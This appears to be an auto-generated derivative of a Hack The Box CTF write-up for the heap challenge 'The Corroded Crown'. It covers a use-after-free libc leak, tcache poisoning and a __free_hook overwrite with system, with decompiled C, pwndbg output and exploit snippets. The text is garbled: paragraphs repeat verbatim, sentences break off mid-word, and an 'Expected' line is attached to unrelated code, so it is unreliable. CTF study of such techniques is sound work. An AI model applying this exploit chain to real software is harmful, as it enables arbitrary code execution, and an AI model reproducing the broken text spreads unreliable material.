# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-86D3834200A13444`
> Repository: hackthebox/cyber-apocalypse-ctf-2026
> Original path: pwn/The Corroded Crown/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/pwn/The%20Corroded%20Crown/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Cyber Apocalypse CTF 2026
**Difficulty:** 

## Description

The Corroded Crown 9th May 2026 Prepared By: w3th4nds Challenge Author(s): w3th4nds Difficulty: Easy Classification: Official

## Concept

The Corroded Crown 9th May 2026 Prepared By: w3th4nds Challenge Author(s): w3th4nds Difficulty: Easy Classification: Official

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic heap exploitation, Use-After-Free, Tcache poisoning.

## Tools

python, gdb, checksec, ghidra

## Phases

### analysis: Disassembly ⛏️

Loading the binary into Ghidra, we inspect the decompiled code. The forge maintains a global array of relic records in the .bss section: The read_int helper reads up to 0x1f bytes and converts them via atoi. Notice the fixed buffer size---there is no overflow here, but the function trusts the input completely: The forge_relic function allocates a new chunk with malloc and records its size. It only acts when is_used == 0, but there is no validation of the slot's current contents---an empty slot i

```c
/* 00104040  Relic relic[64] */
typedef struct Relic {
    char * ptr;
    int    size;
    char   is_used;
} Relic;
```

**Expected:** gives us a classical UAF primitive: Read (inspect) to leak pointers from freed chunks.

### analysis: Disassembly ⛏️ (command 2)

Loading the binary into Ghidra, we inspect the decompiled code. The forge maintains a global array of relic records in the .bss section: The read_int helper reads up to 0x1f bytes and converts them via atoi. Notice the fixed buffer size---there is no overflow here, but the function trusts the input completely: The forge_relic function allocates a new chunk with malloc and records its size. It only acts when is_used == 0, but there is no validation of the slot's current contents---an empty slot i

```c
/* 00101329  read_int */
int read_int(void)
{
  char local_28 [32];
  
  memset(local_28,0,0x20);
  readline(local_28,0x1f);
  return atoi(local_28);
}
```

**Expected:** gives us a classical UAF primitive: Read (inspect) to leak pointers from freed chunks.

### analysis: Disassembly ⛏️ (command 3)

Loading the binary into Ghidra, we inspect the decompiled code. The forge maintains a global array of relic records in the .bss section: The read_int helper reads up to 0x1f bytes and converts them via atoi. Notice the fixed buffer size---there is no overflow here, but the function trusts the input completely: The forge_relic function allocates a new chunk with malloc and records its size. It only acts when is_used == 0, but there is no validation of the slot's current contents---an empty slot i

```c
/* 001013aa  forge_relic */
void forge_relic(void)
{
  int iVar1;
  int iVar2;
  
  printf("\n[*] The forge roars to life. Molten memory takes shape...\n");
  printf("[?] Choose a shelf for the new relic (index): ");
  iVar1 = read_int();
  printf("[?] How much metal shall we shape? (size): ");
  iVar2 = read_int();
  if ((iVar1 < 0) || (0x3f < iVar1)) {
    fwrite("[ERROR] Invalid index\n",1,0x16,stderr);
                    /* WARNING: Subroutine does not return */
    exit(0x520);
  }
  if (iVar2 < 0) {
    fwrite("[ERROR] Invalid size\n",1,0x15,stderr);
                    /* WARNING: Subroutine does not return */
    exit(0x520);
  }
  if (relic[iVar1].is_used == '\0') {
    relic[iVar1].ptr = (char *)malloc((long)iVar2);
    relic[iVar1].size = iVar2;
    relic[iVar1].is_used = '\x01';
    printf("[+] The relic has been forged and placed upon shelf %d.\n",iVar1);
  }
  else {
    printf("[!] That shelf already holds a relic. The forge refuses.\n");
  }
  return;
}
```

**Expected:** gives us a classical UAF primitive: Read (inspect) to leak pointers from freed chunks.

### analysis: Step 1 --- Leaking libc via Unsorted Bin

We allocate a chunk of size 0x500 (index 0) and a guard chunk of size 0x80 (index 1) to prevent top-chunk consolidation. After freeing index 0, it enters the unsorted bin: The fd and bk pointers of the freed chunk now point into main_arena inside libc. Inspecting the freed chunk leaks the unsorted bin address: From this leak we calculate the libc base:

```bash
pwndbg> heapbins
fastbins
empty
tcachebins
empty
unsortedbin
all: 0x5555555592a0 --▸ 0x7ffff7fb1be0 (main_arena+96) ◂-- 0x5555555592a0
```

### analysis: Step 1 --- Leaking libc via Unsorted Bin (command 2)

We allocate a chunk of size 0x500 (index 0) and a guard chunk of size 0x80 (index 1) to prevent top-chunk consolidation. After freeing index 0, it enters the unsorted bin: The fd and bk pointers of the freed chunk now point into main_arena inside libc. Inspecting the freed chunk leaks the unsorted bin address: From this leak we calculate the libc base:

```bash
pwndbg> x/4gx 0x5555555592a0
0x5555555592a0:	0x00007ffff7fb1be0	0x00007ffff7fb1be0
0x5555555592b0:	0x0000000000000000	0x0000000000000511
```

### analysis: Step 1 --- Leaking libc via Unsorted Bin (command 3)

We allocate a chunk of size 0x500 (index 0) and a guard chunk of size 0x80 (index 1) to prevent top-chunk consolidation. After freeing index 0, it enters the unsorted bin: The fd and bk pointers of the freed chunk now point into main_arena inside libc. Inspecting the freed chunk leaks the unsorted bin address: From this leak we calculate the libc base:

```python
libc_base = leak - 0x1ecbe0
__free_hook = libc_base + 0x1eee48
system = libc_base + 0x52290
```

### analysis: Step 2 --- Tcache Poisoning

Next, we allocate two 0x80 chunks (indices 2, 3) and free them both. In glibc 2.31, the tcache is LIFO, so the chain becomes: We can verify this in the debugger: Using UAF on chunk 3 (index 3), we overwrite its next pointer with free_hook. Note that tcache stores user-data pointers directly (unlike fastbins which store chunk addresses at fd, i.e. user_ptr - 0x10). Therefore we poison with free_hook itself, not free_hook - 0x10: After poisoning, the tcache chain looks like this:

Documented artifact:
tcache[0x80] -> chunk_3 -> chunk_2 -> NULL   (count = 2)

### analysis: Step 2 --- Tcache Poisoning (command 2)

Next, we allocate two 0x80 chunks (indices 2, 3) and free them both. In glibc 2.31, the tcache is LIFO, so the chain becomes: We can verify this in the debugger: Using UAF on chunk 3 (index 3), we overwrite its next pointer with free_hook. Note that tcache stores user-data pointers directly (unlike fastbins which store chunk addresses at fd, i.e. user_ptr - 0x10). Therefore we poison with free_hook itself, not free_hook - 0x10: After poisoning, the tcache chain looks like this:

```bash
pwndbg> tcachebins
tcachebins[0x90]  [  2]: 0x555555559360 --▸ 0x5555555592a0 --▸ 0x0
```

### analysis: Step 2 --- Tcache Poisoning (command 3)

Next, we allocate two 0x80 chunks (indices 2, 3) and free them both. In glibc 2.31, the tcache is LIFO, so the chain becomes: We can verify this in the debugger: Using UAF on chunk 3 (index 3), we overwrite its next pointer with free_hook. Note that tcache stores user-data pointers directly (unlike fastbins which store chunk addresses at fd, i.e. user_ptr - 0x10). Therefore we poison with free_hook itself, not free_hook - 0x10: After poisoning, the tcache chain looks like this:

```python
rf.inscribe(3, p64(__free_hook))
```

### analysis: Step 3 --- Allocating at __free_hook

We perform two allocations of size 0x80. The first pops chunk 3 (legitimate), and the second returns free_hook: In the debugger we confirm that index 5 now points to free_hook: We overwrite free_hook with system: Verification:

```python
rf.forge(4, 0x80)   # pops chunk_3
rf.forge(5, 0x80)   # returns __free_hook
```

### analysis: Step 3 --- Allocating at __free_hook (command 2)

We perform two allocations of size 0x80. The first pops chunk 3 (legitimate), and the second returns free_hook: In the debugger we confirm that index 5 now points to free_hook: We overwrite free_hook with system: Verification:

```bash
pwndbg> x/gx &relic[5].ptr
0x555555558068:	0x00007ffff7fbce48
```

### analysis: Step 3 --- Allocating at __free_hook (command 3)

We perform two allocations of size 0x80. The first pops chunk 3 (legitimate), and the second returns free_hook: In the debugger we confirm that index 5 now points to free_hook: We overwrite free_hook with system: Verification:

```python
rf.inscribe(5, p64(system))
```

## Source

- Repository: `hackthebox/cyber-apocalypse-ctf-2026`
- Path: `pwn/The Corroded Crown/README.md`
- Commit: `9f0a3510866870cff3447ad1a21645c1c911d753`
- URL: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/pwn/The%20Corroded%20Crown/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
